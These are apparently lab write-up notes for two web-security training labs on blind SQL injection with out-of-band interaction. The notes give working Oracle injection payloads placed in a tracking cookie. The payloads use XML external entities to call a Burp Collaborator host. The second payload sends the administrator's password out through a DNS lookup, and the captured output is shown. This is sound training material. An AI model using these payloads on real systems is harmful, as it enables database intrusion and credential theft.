## Lab 14: Blind SQL injection with out-of-band interaction

### Vulnerability
Tracking cookie has `SQL` vulnerability

### Steps
1. Set `Cookie` in **Burp Repeater** value for `DNS` server from **Burp Collaborator** to:

```sql
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//oxpr6ujr2z1yvs3appcrpayqxh38r9fy.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
```
`XML` code:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
    <!ENTITY % remote SYSTEM "http://oxpr6ujr2z1yvs3appcrpayqxh38r9fy.oastify.com/">
    %remote;
]>
```
2. Send request
3. Observe **Burp Collaborator** 
![alt text](image-4.png)

## Lab 15: Blind SQL injection with out-of-band data exfiltration

Same steps as above but `SQL` injection attack:
```sql
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.xuv033g0z8y7s10jmy90mjvzuq0hojc8.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
```
`XML` code:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
    <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.xuv033g0z8y7s10jmy90mjvzuq0hojc8.oastify.com/">
    %remote;
]>
```
Attack result:
![alt text](image-5.png)
Output:
`ioulul1qw6iviyhqmuhl.xuv033g0z8y7s10jmy90mjvzuq0hojc8.oastify.com` where:
- `ioulul1qw6iviyhqmuhl` is the password
- `xuv033g0z8y7s10jmy90mjvzuq0hojc8.oastify.com` is the `DNS url`